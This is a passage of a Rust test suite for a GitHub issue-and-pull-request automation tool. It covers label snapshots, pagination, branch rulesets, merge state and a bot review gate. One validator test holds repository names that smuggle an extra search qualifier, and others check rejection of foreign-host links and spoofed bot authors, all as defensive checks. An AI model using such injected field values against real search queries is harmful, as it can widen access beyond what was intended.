            Answer::ok(main.as_str()),
            Answer::ok(
                r#"{"data":{"nodes":[{"id":"PRRC_abc","lastEditedAt":"2026-10-04T11:05:00Z"}]}}"#,
            ),
        ]);
        assert!(is_parse(&feedback_error(&garbled)));
    }

    // ----- the snapshot -----

    /// One issue as the snapshot's search answers it.
    fn search_node(number: u64, labels: &[&str]) -> Value {
        json!({
            "number": number,
            "title": format!("Issue {number}"),
            "body": format!("Body of {number}"),
            "updatedAt": "2026-11-28T10:00:00Z",
            "author": {"login": "tomkaczocha"},
            "assignees": {"nodes": [{"login": "rawphp"}]},
            "labels": {"nodes": labels.iter().map(|l| json!({"name": l})).collect::<Vec<_>>()},
        })
    }

    /// One page of the snapshot's search, with `next` the cursor of a page after it.
    fn search_page(nodes: Vec<Value>, next: Option<&str>) -> String {
        json!({"data": {
            "search": {
                "pageInfo": {"hasNextPage": next.is_some(), "endCursor": next},
                "nodes": nodes,
            },
            "rateLimit": {"cost": 2, "remaining": 4990, "limit": 5000, "resetAt": "2026-11-28T11:00:00Z"},
        }})
        .to_string()
    }

    fn at(seconds: u64) -> std::time::Duration {
        std::time::Duration::from_secs(seconds)
    }

    #[test]
    fn snapshot_sends_one_search_naming_every_factory_label_and_reads_each_issue() {
        let fake = FakeTracker::answering([Answer::ok(search_page(
            vec![search_node(5, &["factory:ready", "phase:1"])],
            None,
        ))]);
        let read = snapshot(&fake, REPO, at(7)).unwrap();
        let calls = fake.calls();
        assert_eq!(calls.len(), 1, "{calls:?}");
        assert_eq!(calls[0][..2], args(&["api", "graphql"])[..]);
        let query = calls[0]
            .iter()
            .find_map(|arg| arg.strip_prefix("query="))
            .unwrap();
        for part in [
            "search(type: ISSUE, first: 100, after: $after, query: $q)",
            "pageInfo { hasNextPage endCursor }",
            "number title body updatedAt author { login } assignees(first: 10) { nodes { login } } labels(first: 30) { nodes { name } }",
            "rateLimit { cost remaining limit resetAt }",
        ] {
            assert!(query.contains(part), "{part}: {query}");
        }
        let q = format!(
            "q=repo:{REPO} is:issue is:open label:factory:ready,factory:triage,factory:needs-info,factory:building,factory:pr-open,factory:stuck,factory:proposed"
        );
        assert!(calls[0].contains(&q), "{:?}", calls[0]);
        assert!(
            !calls[0].iter().any(|arg| arg.starts_with("after=")),
            "the first page asks for no cursor: {:?}",
            calls[0]
        );
        assert_eq!(read.read_at, at(7));
        assert!(!read.cut);
        assert_eq!(
            read.issues,
            vec![SnapshotIssue {
                number: 5,
                title: "Issue 5".into(),
                body: "Body of 5".into(),
                updated_at: "2026-11-28T10:00:00Z".into(),
                author: Some("tomkaczocha".into()),
                assignees: vec!["rawphp".into()],
                labels: vec!["factory:ready".into(), "phase:1".into()],
            }]
        );
        assert_eq!(read.issue(5), read.issues.first());
        assert_eq!(read.issue(6), None);
    }

    #[test]
    fn snapshot_asks_for_the_labels_in_the_order_its_query_always_named_them() {
        assert_eq!(
            snapshot_labels(),
            "factory:ready,factory:triage,factory:needs-info,factory:building,\
             factory:pr-open,factory:stuck,factory:proposed"
        );
    }

    #[test]
    fn snapshot_names_every_factory_label_but_none_other() {
        let names: Vec<&str> = SNAPSHOT_STATES.map(State::label).to_vec();
        let mut every: Vec<&str> = State::ALL.iter().map(|state| state.label()).collect();
        every.sort_unstable();
        let mut sorted = names.clone();
        sorted.sort_unstable();
        assert_eq!(sorted, every);
    }

    #[test]
    fn snapshot_reads_every_page_by_its_cursor_as_one_read() {
        let fake = FakeTracker::answering([
            Answer::ok(search_page(
                vec![search_node(5, &["factory:ready"])],
                Some("c1"),
            )),
            Answer::ok(search_page(vec![search_node(6, &["factory:triage"])], None)),
        ]);
        let read = snapshot(&fake, REPO, at(0)).unwrap();
        let calls = fake.calls();
        assert_eq!(calls.len(), 2, "{calls:?}");
        assert!(calls[1].contains(&"after=c1".to_string()), "{:?}", calls[1]);
        assert_eq!(
            read.issues.iter().map(|i| i.number).collect::<Vec<_>>(),
            vec![5, 6]
        );
        assert!(!read.cut);
    }

    #[test]
    fn snapshot_reads_at_most_ten_pages_and_more_left_cuts_every_state() {
        let fake = FakeTracker::new();
        for n in 0..11 {
            fake.then(Answer::ok(search_page(
                vec![search_node(n, &["factory:ready"])],
                Some(&format!("c{n}")),
            )));
        }
        let read = snapshot(&fake, REPO, at(0)).unwrap();
        assert_eq!(fake.calls().len(), SNAPSHOT_PAGES);
        assert_eq!(SNAPSHOT_PAGES, 10);
        assert!(read.cut);
        for state in State::ALL {
            assert!(read.listing(state).cut, "{state:?}");
        }
    }

    #[test]
    fn snapshot_of_exactly_ten_pages_with_none_left_is_not_cut() {
        let fake = FakeTracker::new();
        for n in 0..SNAPSHOT_PAGES as u64 {
            let next = (n + 1 < SNAPSHOT_PAGES as u64).then(|| format!("c{n}"));
            fake.then(Answer::ok(search_page(
                vec![search_node(n, &["factory:ready"])],
                next.as_deref(),
            )));
        }
        let read = snapshot(&fake, REPO, at(0)).unwrap();
        assert_eq!(fake.calls().len(), SNAPSHOT_PAGES);
        assert!(!read.cut);
        assert_eq!(read.issues.len(), SNAPSHOT_PAGES);
    }

    #[test]
    fn snapshot_with_a_page_that_says_more_but_names_no_cursor_is_a_parse_error() {
        let fake = FakeTracker::answering([Answer::ok(
            json!({"data": {
                "search": {"pageInfo": {"hasNextPage": true, "endCursor": null}, "nodes": []},
                "rateLimit": null,
            }})
            .to_string(),
        )]);
        let error = snapshot(&fake, REPO, at(0)).unwrap_err();
        assert!(is_parse(&error), "{error}");
    }

    #[test]
    fn snapshot_keeps_an_issue_two_pages_both_name_once_and_skips_what_is_not_an_issue() {
        let fake = FakeTracker::answering([
            Answer::ok(search_page(
                vec![search_node(5, &["factory:ready"]), json!({})],
                Some("c1"),
            )),
            Answer::ok(search_page(vec![search_node(5, &["factory:ready"])], None)),
        ]);
        let read = snapshot(&fake, REPO, at(0)).unwrap();
        assert_eq!(
            read.issues.iter().map(|i| i.number).collect::<Vec<_>>(),
            vec![5]
        );
    }

    #[test]
    fn snapshot_reads_an_issue_with_no_author_or_body() {
        let mut node = search_node(5, &["factory:ready"]);
        node["author"] = Value::Null;
        node["body"] = json!("");
        let fake = FakeTracker::answering([Answer::ok(search_page(vec![node], None))]);
        let read = snapshot(&fake, REPO, at(0)).unwrap();
        assert_eq!(read.issues[0].author, None);
        assert_eq!(read.issues[0].body, "");
    }

    #[test]
    fn snapshot_of_a_repo_not_written_as_owner_name_calls_nothing() {
        for repo in [
            "softfac",
            "rawphp/softfac label:x",
            "rawphp/soft fac",
            "a/b/c",
        ] {
            let fake = FakeTracker::new();
            let error = snapshot(&fake, repo, at(0)).unwrap_err();
            assert!(
                matches!(
                    error,
                    TrackerError::Other {
                        kind: OtherKind::InvalidArgument,
                        ..
                    }
                ),
                "{repo}: {error}"
            );
            assert!(fake.calls().is_empty(), "{repo}");
        }
    }

    #[test]
    fn snapshot_that_is_not_a_search_answer_is_a_parse_error() {
        let fake = FakeTracker::answering([Answer::ok("{\"data\": {}}")]);
        let error = snapshot(&fake, REPO, at(0)).unwrap_err();
        assert!(is_parse(&error), "{error}");
    }

    #[test]
    fn snapshot_records_the_label_writes_the_tracker_counted_for_the_repo_before_the_search() {
        let fake = FakeTracker::new();
        let edit = args(&[
            "issue",
            "edit",
            "5",
            "--repo",
            REPO,
            "--add-label",
            "factory:triage",
        ]);
        fake.on(edit.clone(), Answer::ok(""))
            .on(edit.clone(), Answer::ok(""));
        fake.gh(&edit).unwrap();
        fake.gh(&edit).unwrap();
        fake.then(Answer::ok(search_page(vec![], None)));
        let read = snapshot(&fake, REPO, at(0)).unwrap();
        assert_eq!(read.label_writes, 2);
    }

    #[test]
    fn a_snapshot_lists_each_state_from_its_label_and_an_issue_with_two_in_both() {
        let fake = FakeTracker::answering([Answer::ok(search_page(
            vec![
                search_node(5, &["factory:ready"]),
                search_node(6, &["factory:triage"]),
                search_node(7, &["factory:ready", "factory:triage", "postponed"]),
            ],
            None,
        ))]);
        let read = snapshot(&fake, REPO, at(0)).unwrap();
        let numbers = |state: State| -> Vec<u64> {
            read.listing(state).items.iter().map(|i| i.number).collect()
        };
        assert_eq!(numbers(State::Ready), vec![5, 7]);
        assert_eq!(numbers(State::Triage), vec![6, 7]);
        assert!(numbers(State::Building).is_empty());
        assert_eq!(
            read.listing(State::Ready).items[1],
            IssueSummary {
                number: 7,
                title: "Issue 7".into(),
                assignees: vec!["rawphp".into()],
                labels: vec![
                    "factory:ready".into(),
                    "factory:triage".into(),
                    "postponed".into()
                ],
            }
        );
        assert!(!read.listing(State::Ready).cut);
    }

    #[test]
    fn a_state_past_the_limit_is_cut_and_the_others_are_not() {
        let fake = FakeTracker::answering([
            Answer::ok(search_page(
                (1..=100)
                    .map(|n| search_node(n, &["factory:stuck"]))
                    .collect(),
                Some("c1"),
            )),
            Answer::ok(search_page(
                (101..=200)
                    .map(|n| search_node(n, &["factory:stuck"]))
                    .collect(),
                Some("c2"),
            )),
            Answer::ok(search_page(
                vec![
                    search_node(201, &["factory:stuck"]),
                    search_node(202, &["factory:ready"]),
                ],
                None,
            )),
        ]);
        let read = snapshot(&fake, REPO, at(0)).unwrap();
        let stuck = read.listing(State::Stuck);
        assert!(stuck.cut);
        assert_eq!(stuck.items.len(), LIST_LIMIT);
        assert_eq!(
            stuck.items.iter().map(|i| i.number).collect::<Vec<_>>(),
            (1..=200).collect::<Vec<u64>>()
        );
        let ready = read.listing(State::Ready);
        assert!(!ready.cut);
        assert_eq!(ready.items.len(), 1);
    }

    #[test]
    fn a_snapshots_age_is_read_on_the_clock_it_was_read_on() {
        let read = IssueSnapshot {
            read_at: at(30),
            label_writes: 0,
            issues: vec![],
            cut: false,
        };
        assert_eq!(read.age(at(90)), at(60));
        assert_eq!(read.age(at(10)), at(0), "a clock behind the read is no age");
    }

    mod merge_reads {
        use super::*;

        const HEAD: &str = "6dcb09b5b57875f334f61aebed695e2e4193db5e";

        fn rules_call() -> Vec<String> {
            args(&[
                "api",
                "repos/rawphp/softfac/rules/branches/release%2F2.0?per_page=100",
                "--paginate",
            ])
        }

        fn status_checks(id: u64, contexts: &[&str], strict: bool) -> Value {
            json!({
                "type": "required_status_checks",
                "ruleset_source_type": "Repository",
                "ruleset_source": REPO,
                "ruleset_id": id,
                "parameters": {
                    "strict_required_status_checks_policy": strict,
                    "do_not_enforce_on_create": false,
                    "required_status_checks": contexts
                        .iter()
                        .map(|context| json!({"context": context, "integration_id": ACTIONS_APP_ID}))
                        .collect::<Vec<_>>(),
                },
            })
        }

        fn other_rule(id: u64) -> Value {
            json!({
                "type": "deletion",
                "ruleset_source_type": "Organization",
                "ruleset_source": "rawphp",
                "ruleset_id": id,
            })
        }

        #[test]
        fn branch_rules_gives_each_status_check_rule_and_every_ruleset_on_every_page() {
            let fake = FakeTracker::new();
            fake.on(
                rules_call(),
                Answer::ok(format!(
                    "{}\n{}",
                    json!([other_rule(9), status_checks(42, &["gate", "web"], true)]),
                    json!([other_rule(42), status_checks(43, &[], false)]),
                )),
            );
            let got = branch_rules(&fake, REPO, "release/2.0").unwrap();
            assert_eq!(
                got,
                BranchRules {
                    rulesets: vec![9, 42, 43],
                    checks: vec![
                        ChecksRule {
                            ruleset: 42,
                            contexts: names(&["gate", "web"]),
                            strict: true,
                        },
                        ChecksRule {
                            ruleset: 43,
                            contexts: vec![],
                            strict: false,
                        },
                    ],
                }
            );
            assert_eq!(fake.calls(), vec![rules_call()]);
        }

        #[test]
        fn a_branch_with_no_rules_has_none_and_an_unreadable_rule_is_an_error() {
            let none = FakeTracker::answering([Answer::ok("[]")]);
            assert_eq!(
                branch_rules(&none, REPO, "main").unwrap(),
                BranchRules::default()
            );
            for bad in [
                json!([{"type": "required_status_checks", "ruleset_id": 1}]),
                json!([{"type": "deletion"}]),
                json!({"message": "x"}),
            ] {
                let fake = FakeTracker::answering([Answer::ok(bad.to_string())]);
                let error = branch_rules(&fake, REPO, "main").unwrap_err();
                assert!(is_parse(&error), "{bad}: {error}");
            }
            let fake = FakeTracker::answering([]);
            branch_rules(&fake, REPO, "a//b").unwrap_err();
            assert_eq!(fake.calls(), Vec::<Vec<String>>::new());
        }

        #[test]
        fn a_private_repo_whose_plan_has_no_rulesets_has_no_rules_and_any_other_refusal_is_an_error()
         {
            for stderr in [
                "gh: Upgrade to GitHub Pro or make this repository public to enable this feature. (HTTP 403)",
                "gh: Upgrade to GitHub Team or make this repository public to enable this feature. (HTTP 403)\n",
            ] {
                let fake = FakeTracker::answering([Answer::fail(1, stderr)]);
                assert_eq!(
                    branch_rules(&fake, REPO, "main").unwrap(),
                    BranchRules::default(),
                    "{stderr}"
                );
            }
            for stderr in [
                "gh: Resource not accessible by integration (HTTP 403)",
                "gh: Upgrade to GitHub Pro to see this. (HTTP 403)",
                "gh: Upgrade to GitHub Pro or make this repository public to enable this feature. (HTTP 500)",
                "gh: API rate limit exceeded (HTTP 403)",
                "gh: Not Found (HTTP 404)",
            ] {
                let fake = FakeTracker::answering([Answer::fail(1, stderr)]);
                assert!(branch_rules(&fake, REPO, "main").is_err(), "{stderr}");
            }
        }

        #[test]
        fn a_ruleset_gives_its_name_and_whether_the_login_can_bypass_it() {
            let recorded = json!({
                "id": 42,
                "name": "main is protected",
                "target": "branch",
                "source_type": "Repository",
                "source": REPO,
                "enforcement": "active",
                "conditions": {"ref_name": {"include": ["~DEFAULT_BRANCH"], "exclude": []}},
                "rules": [{"type": "deletion"}],
                "current_user_can_bypass": "never",
            });
            let mut silent = recorded.clone();
            silent
                .as_object_mut()
                .unwrap()
                .remove("current_user_can_bypass");
            for (reply, bypass) in [(recorded, Some("never")), (silent, None)] {
                let fake = FakeTracker::answering([Answer::ok(reply.to_string())]);
                assert_eq!(
                    ruleset(&fake, REPO, 42).unwrap(),
                    RulesetView {
                        name: "main is protected".into(),
                        current_user_can_bypass: bypass.map(str::to_owned),
                    }
                );
                assert_eq!(
                    fake.calls(),
                    vec![args(&["api", "repos/rawphp/softfac/rulesets/42"])]
                );
            }
        }

        fn pull(mergeable: Value) -> Value {
            json!({
                "number": 7,
                "state": "open",
                "draft": false,
                "merged": false,
                "merged_by": null,
                "merge_commit_sha": "e5bd3914e2e596debea16f433f57875b5b90bcd6",
                "mergeable": mergeable,
                "mergeable_state": "clean",
                "user": {"login": "octo-factory[bot]", "id": 1, "type": "Bot"},
                "head": {"ref": "fac/7-1", "sha": HEAD, "repo": {"full_name": REPO}},
                "base": {"ref": "main", "sha": BASE_SHA, "repo": {"full_name": REPO}},
            })
        }

        #[test]
        fn a_pull_to_merge_gives_what_the_merge_rule_asks_of_it() {
            for (reported, mergeable) in [
                (json!(true), Mergeable::Mergeable),
                (json!(false), Mergeable::Conflicting),
                (Value::Null, Mergeable::Unknown),
            ] {
                let fake = FakeTracker::answering([Answer::ok(pull(reported).to_string())]);
                assert_eq!(
                    pull_to_merge(&fake, REPO, 7).unwrap(),
                    PullToMerge {
                        author: Some(Actor {
                            typename: Some("Bot".into()),
                            login: "octo-factory[bot]".into(),
                        }),
                        open: true,
                        draft: false,
                        merged: false,
                        merged_by: None,
                        merge_commit_sha: Some("e5bd3914e2e596debea16f433f57875b5b90bcd6".into()),
                        head_sha: HEAD.into(),
                        head_repo: Some(REPO.into()),
                        base_ref: "main".into(),
                        mergeable,
                    }
                );
                assert_eq!(
                    fake.calls(),
                    vec![args(&["api", "repos/rawphp/softfac/pulls/7"])]
                );
            }
        }

        #[test]
        fn a_merged_pull_says_who_merged_it_and_a_deleted_fork_and_author_are_none() {
            let mut merged = pull(Value::Null);
            merged["state"] = json!("closed");
            merged["merged"] = json!(true);
            merged["merged_by"] = json!({"login": "alice", "type": "User"});
            merged["user"] = Value::Null;
            merged["head"]["repo"] = Value::Null;
            let fake = FakeTracker::answering([Answer::ok(merged.to_string())]);
            let got = pull_to_merge(&fake, REPO, 7).unwrap();
            assert!(got.merged && !got.open);
            assert_eq!(
                got.merged_by,
                Some(Actor {
                    typename: Some("User".into()),
                    login: "alice".into(),
                })
            );
            assert_eq!((got.author, got.head_repo), (None, None));
        }

        #[test]
        fn a_checks_workflow_run_gives_its_event_head_and_pull_requests() {
            const LINK: &str = "https://github.com/rawphp/softfac/actions/runs/77/job/501";
            let fake = FakeTracker::new();
            let call = args(&["api", "repos/rawphp/softfac/actions/runs/77"]);
            fake.on(
                call.clone(),
                Answer::ok(
                    json!({
                        "id": 77,
                        "event": "pull_request",
                        "status": "completed",
                        "head_sha": HEAD,
                        "head_branch": "fac/7-1",
                        "head_repository": {"id": 1, "full_name": REPO},
                        "pull_requests": [{
                            "id": 5,
                            "number": 7,
                            "head": {"ref": "fac/7-1", "sha": HEAD},
                            "base": {"ref": "main", "sha": BASE_SHA},
                        }],
                    })
                    .to_string(),
                ),
            );
            assert_eq!(
                workflow_run(&fake, REPO, LINK).unwrap(),
                WorkflowRun {
                    event: "pull_request".into(),
                    head_sha: HEAD.into(),
                    head_branch: Some("fac/7-1".into()),
                    head_repo: Some(REPO.into()),
                    pulls: vec![RunPull {
                        number: 7,
                        base_ref: "main".into(),
                    }],
                }
            );
            assert_eq!(fake.calls(), vec![call]);
            for elsewhere in [
                "https://github.com/rawphp/other/actions/runs/77/job/501",
                "https://example.com/rawphp/softfac/actions/runs/77/job/501",
                "https://github.com/rawphp/softfac/runs/77",
            ] {
                let none = FakeTracker::answering([]);
                workflow_run(&none, REPO, elsewhere).unwrap_err();
                assert_eq!(none.calls(), Vec::<Vec<String>>::new());
            }
        }

        fn head_answer(pull: Value) -> FakeTracker {
            let fake = FakeTracker::new();
            fake.on(
                issue_query_args(REPO, PULL_HEAD_QUERY, 7).unwrap(),
                Answer::ok(json!({"data": {"repository": {"pullRequest": pull}}}).to_string()),
            );
            fake
        }

        #[test]
        fn a_pull_requests_head_says_whether_it_was_retargeted_or_shares_its_branch() {
            let head = |moved: Value, pulls: Value| {
                let fake = head_answer(json!({
                    "headRefName": "fac/7-1",
                    "timelineItems": {"nodes": moved},
                    "headRef": {"associatedPullRequests": {"nodes": pulls}},
                }));
                pull_head(&fake, REPO, 7).unwrap()
            };
            let moved = json!([{"__typename": "BaseRefChangedEvent"}]);
            for (moved, pulls, retargeted, shared) in [
                (json!([]), json!([{"number": 7}]), false, false),
                (moved, json!([{"number": 7}]), true, false),
                (
                    json!([]),
                    json!([{"number": 7}, {"number": 9}]),
                    false,
                    true,
                ),
            ] {
                let expected = PullHead {
                    branch: "fac/7-1".into(),
                    retargeted,
                    shared,
                    gone: false,
                };
                assert_eq!(head(moved, pulls), expected);
            }
        }

        #[test]
        fn a_pull_request_whose_branch_was_deleted_says_so_and_a_missing_one_is_an_error() {
            let deleted =
                json!({"headRefName": "fac/7-1", "timelineItems": {"nodes": []}, "headRef": null});
            let expected = PullHead {
                branch: "fac/7-1".into(),
                retargeted: false,
                shared: false,
                gone: true,
            };
            assert_eq!(pull_head(&head_answer(deleted), REPO, 7).unwrap(), expected);
            pull_head(&head_answer(Value::Null), REPO, 7).unwrap_err();
        }

        fn state_call(query: &str, after: Option<&str>) -> Vec<String> {
            let mut call = issue_query_args(REPO, query, 7).unwrap();
            if let Some(after) = after {
                call.push("-f".into());
                call.push(format!("after={after}"));
            }
            call
        }

        fn state_page(list: &str, nodes: Value, next: Option<&str>) -> Answer {
            Answer::ok(
                json!({"data": {"repository": {"pullRequest": {(list): {
                    "pageInfo": {"hasNextPage": next.is_some(), "endCursor": next},
                    "nodes": nodes,
                }}}}})
                .to_string(),
            )
        }

        fn threads(resolved: &[bool], next: Option<&str>) -> Answer {
            let nodes: Vec<Value> = resolved.iter().map(|r| json!({"isResolved": r})).collect();
            state_page("reviewThreads", json!(nodes), next)
        }

        fn reviews(states: &[(&str, &str)], next: Option<&str>) -> Answer {
            let nodes: Vec<Value> = states
                .iter()
                .map(|(login, state)| json!({"state": state, "author": {"login": login}}))
                .collect();
            state_page("latestOpinionatedReviews", json!(nodes), next)
        }

        #[test]
        fn the_review_state_counts_threads_on_every_page_and_names_each_latest_review() {
            let fake = FakeTracker::new();
            fake.on(
                state_call(THREADS_QUERY, None),
                threads(&[true, false], Some("c1")),
            );
            fake.on(
                state_call(THREADS_QUERY, Some("c1")),
                threads(&[false, true], None),
            );
            fake.on(
                state_call(LATEST_REVIEWS_QUERY, None),
                reviews(&[("alice", "APPROVED")], Some("r1")),
            );
            fake.on(
                state_call(LATEST_REVIEWS_QUERY, Some("r1")),
                reviews(&[("bob", "CHANGES_REQUESTED")], None),
            );
            let got = review_state(&fake, REPO, 7, &[]).unwrap();
            assert_eq!(got.threads, vec![true, false, false, true]);
            assert_eq!(got.unresolved_threads(), 2);
            assert_eq!(
                got.reviews,
                vec![
                    LatestReview {
                        reviewer: Some("alice".into()),
                        state: "APPROVED".into(),
                    },
                    LatestReview {
                        reviewer: Some("bob".into()),
                        state: "CHANGES_REQUESTED".into(),
                    },
                ]
            );
            assert_eq!(got.changes_requested(), 1);
            assert_eq!(fake.calls().len(), 4);
        }

        #[test]
        fn a_review_state_cut_short_is_an_error_never_a_clean_one() {
            let gone = json!({"data": {"repository": {"pullRequest": null}}}).to_string();
            let stuck_page = || threads(&[true], Some("c1"));
            let no_cursor = json!({"data": {"repository": {"pullRequest": {"reviewThreads": {
                "pageInfo": {"hasNextPage": true, "endCursor": null}, "nodes": [],
            }}}}})
            .to_string();
            for answers in [
                vec![Answer::ok(gone)],
                vec![stuck_page(), stuck_page()],
                vec![Answer::ok(no_cursor)],
                vec![threads(&[true], Some("c1")), Answer::fail(1, "boom")],
                vec![threads(&[true], None), Answer::fail(1, "boom")],
            ] {
                let fake = FakeTracker::answering(answers);
                review_state(&fake, REPO, 7, &[]).unwrap_err();
            }
        }

        mod review_gate_threads {
            use super::*;

            const EPOCH: &str = "4f305767081b242b7f0f311d77fb88ebdb3282eb";
            const APP: &str = "foundry-by-original-solutions";

            fn own_bots() -> Vec<String> {
                vec![format!("{APP}[bot]")]
            }

            fn finding(severity: &str, more: &[&str]) -> String {
                let mut parts = vec![
                    format!("<!-- review-gate-v2:finding {EPOCH} f1 -->"),
                    format!("**The warning repeats on every pass** · {severity}"),
                    "Scenario: GitHub keeps refusing the delete.".to_owned(),
                    "Fix: Warn only when the text changes.".to_owned(),
                ];
                parts.extend(more.iter().map(|part| (*part).to_owned()));
                parts.join("\n\n")
            }

            fn marked(marker: &str) -> String {
                format!("{marker}\n\n**A title** · nit\n\nScenario: x")
            }

            fn comments(total: u64, typename: &str, body: &str) -> Value {
                by(total, &json!({"__typename": typename, "login": APP}), body)
            }

            fn by(total: u64, author: &Value, body: &str) -> Value {
                json!({"totalCount": total, "nodes": [{"body": body, "author": author}]})
            }

            fn open(comments: Value) -> Value {
                json!({"isResolved": false, "comments": comments})
            }

            fn bot(body: &str) -> Value {
                open(comments(1, "Bot", body))
            }

            fn read(nodes: Vec<Value>) -> ReviewState {
                read_with(nodes, &own_bots())
            }

            fn read_with(nodes: Vec<Value>, bots: &[String]) -> ReviewState {
                let fake = FakeTracker::new();
                fake.on(
                    state_call(THREADS_QUERY, None),
                    state_page("reviewThreads", json!(nodes), None),
                );
                fake.on(state_call(LATEST_REVIEWS_QUERY, None), reviews(&[], None));
                review_state(&fake, REPO, 7, bots).unwrap()
            }

            fn assert_blocks(node: Value) {
                let got = read(vec![node.clone()]);
                assert_eq!(got.threads, [false], "{node}");
                assert_eq!(got.unresolved_threads(), 1, "{node}");
            }

            fn assert_does_not_block(node: Value) {
                let got = read(vec![node.clone()]);
                assert_eq!(got.threads, [true], "{node}");
                assert_eq!(got.unresolved_threads(), 0, "{node}");
            }

            #[test]
            fn the_query_asks_for_the_first_comment_its_author_and_how_many_there_are() {
                assert!(THREADS_QUERY.contains(
                    "nodes { isResolved comments(first: 1) { totalCount nodes { body author { __typename login } } } }"
                ));
            }

            #[test]
            fn nit_fixed_and_settled_findings_leave_no_unresolved_thread() {
                let got = read(vec![
                    bot(&finding("nit", &[])),
                    bot(&finding("action", &["fixed in 4f30576"])),
                    bot(&finding("blocker", &["settled: the caller checks it"])),
                ]);
                assert_eq!(got.threads, [true, true, true]);
                assert_eq!(got.unresolved_threads(), 0);
            }

            #[test]
            fn a_fix_or_a_settlement_counts_in_any_paragraph_after_the_title() {
                for paragraph in [
                    "fixed in 4f30576",
                    &format!("fixed in {EPOCH}"),
                    "  fixed in 4f30576  ",
                    "settled:",
                    "settled: a person said so\non the pull request",
                ] {
                    for severity in ["action", "blocker"] {
                        assert_does_not_block(bot(&finding(severity, &[paragraph])));
                        assert_does_not_block(bot(&finding(severity, &[paragraph, "Also: a"])));
                    }
                }
            }

            #[test]
            fn space_around_the_marker_and_the_title_does_not_matter() {
                let marker = format!("<!-- review-gate-v2:finding {EPOCH} f1 -->");
                for body in [
                    format!("\n\n  {marker}  \n\n\n\n**A title** · nit  \n\nScenario: x"),
                    format!("{marker}\n**A title** · nit\n\nScenario: x"),
                    finding("nit", &[]).replace('\n', "\r\n"),
                    finding("action", &["fixed in 4f30576"]).replace('\n', "\r\n"),
                ] {
                    assert_does_not_block(bot(&body));
                }
            }

            #[test]
            fn a_thread_that_is_no_review_gate_finding_blocks() {
                for body in [
                    "",
                    "Please rename this · nit",
                    "Please rename this\n\nA title · nit\n\nfixed in 4f30576",
                    "settled: we talked about it",
                ] {
                    assert_blocks(bot(body));
                    assert_blocks(open(comments(1, "User", body)));
                }
            }

            #[test]
            fn an_open_action_or_blocker_blocks() {
                for severity in ["action", "blocker"] {
                    for more in [
                        &[][..],
                        &["fixed in 4f3057"],
                        &["fixed in 4F30576"],
                        &["fixed in main123"],
                        &[&format!("fixed in {EPOCH}0")],
                        &["fixed in 4f30576 or so"],
                        &["It was fixed in 4f30576"],
                        &["Not settled: ask again"],
                        &["Another line · nit"],
                    ] {
                        assert_blocks(bot(&finding(severity, more)));
                    }
                    assert_blocks(bot(
                        &finding(severity, &["Also · nit"]).replace('\n', "\r\n")
                    ));
                }
            }

            #[test]
            fn a_title_that_reads_as_a_fix_or_a_settlement_blocks() {
                for title in ["fixed in 4f30576", "settled: **A title** · action"] {
                    let marker = format!("<!-- review-gate-v2:finding {EPOCH} f1 -->");
                    assert_blocks(bot(&format!("{marker}\n\n{title}\n\nScenario: x")));
                }
            }

            #[test]
            fn a_marker_that_is_not_exact_or_not_first_blocks() {
                for marker in [
                    String::new(),
                    "<!-- review-gate-v2:finding -->".to_owned(),
                    format!("<!-- review-gate-v2:finding {EPOCH} -->"),
                    format!("<!-- review-gate-v2:finding {EPOCH}  -->"),
                    format!("<!-- review-gate-v2:finding {EPOCH} f1 f2 -->"),
                    format!("<!-- review-gate-v2:finding {EPOCH} f\t1 -->"),
                    format!("<!-- review-gate-v2:finding {EPOCH} f>1 -->"),
                    format!("<!-- review-gate-v2:finding {} f1 -->", &EPOCH[1..]),
                    format!("<!-- review-gate-v2:finding {EPOCH}0 f1 -->"),
                    format!(
                        "<!-- review-gate-v2:finding {} f1 -->",
                        EPOCH.to_uppercase()
                    ),
                    format!("<!-- review-gate-v2:finding g{} f1 -->", &EPOCH[1..]),
                    format!("<!-- review-gate-v2:state {EPOCH} f1 -->"),
                    format!("<!-- review-gate-v2:finding {EPOCH} f1 --> and more"),
                    format!("> <!-- review-gate-v2:finding {EPOCH} f1 -->"),
                    format!("Look:\n\n<!-- review-gate-v2:finding {EPOCH} f1 -->"),
                ] {
                    assert_blocks(bot(&marked(&marker)));
                }
                assert_blocks(bot(&format!("<!-- review-gate-v2:finding {EPOCH} f1 -->")));
            }

            fn passing_bodies() -> [String; 3] {
                [
                    finding("nit", &[]),
                    finding("action", &["fixed in 4f30576"]),
                    finding("action", &["settled: known"]),
                ]
            }

            #[test]
            fn a_reply_blocks() {
                for body in passing_bodies() {
                    for total in [0, 2, 3] {
                        assert_blocks(open(comments(total, "Bot", &body)));
                    }
                }
            }

            #[test]
            fn a_finding_whose_author_is_not_a_bot_blocks() {
                for body in passing_bodies() {
                    for typename in ["User", "Mannequin", "Organization", "bot", ""] {
                        assert_blocks(open(comments(1, typename, &body)));
                    }
                    for author in [Value::Null, json!({}), json!({"login": APP}), json!("Bot")] {
                        assert_blocks(open(
                            json!({"totalCount": 1, "nodes": [{"body": body, "author": author}]}),
                        ));
                    }
                    assert_blocks(open(json!({"totalCount": 1, "nodes": [{"body": body}]})));
                }
            }

            #[test]
            fn a_finding_by_another_bot_blocks() {
                for body in passing_bodies() {
                    for login in [
                        "github-actions".to_owned(),
                        "copilot-pull-request-reviewer".to_owned(),
                        "review-gate".to_owned(),
                        format!("{APP}-2"),
                        format!("not-{APP}"),
                        APP[1..].to_owned(),
                        "[bot]".to_owned(),
                        String::new(),
                    ] {
                        let author = json!({"__typename": "Bot", "login": login});
                        assert_blocks(open(by(1, &author, &body)));
                    }
                    for author in [
                        json!({"__typename": "Bot"}),
                        json!({"__typename": "Bot", "login": null}),
                        json!({"__typename": "Bot", "login": 7}),
                    ] {
                        assert_blocks(open(by(1, &author, &body)));
                    }
                }
            }

            #[test]
            fn a_finding_blocks_when_the_projects_app_is_not_known() {
                for body in passing_bodies() {
                    for bots in [vec![], vec![String::new()], vec!["[bot]".to_owned()]] {
                        let got = read_with(vec![bot(&body)], &bots);
                        assert_eq!(got.threads, [false], "{bots:?}");
                    }
                }
            }

            #[test]
            fn a_finding_by_any_of_the_projects_apps_does_not_block() {
                let bots = ["other[bot]".to_owned(), format!("{APP}[bot]")];
                for body in passing_bodies() {
                    for login in [APP.to_owned(), APP.to_uppercase(), format!("{APP}[bot]")] {
                        let author = json!({"__typename": "Bot", "login": login});
                        let got = read_with(vec![open(by(1, &author, &body))], &bots);
                        assert_eq!(got.threads, [true], "{login}");
                    }
                }
            }

            #[test]
            fn comments_that_are_missing_empty_or_malformed_block_and_the_rest_is_still_read() {
                let author = json!({"__typename": "Bot", "login": APP});
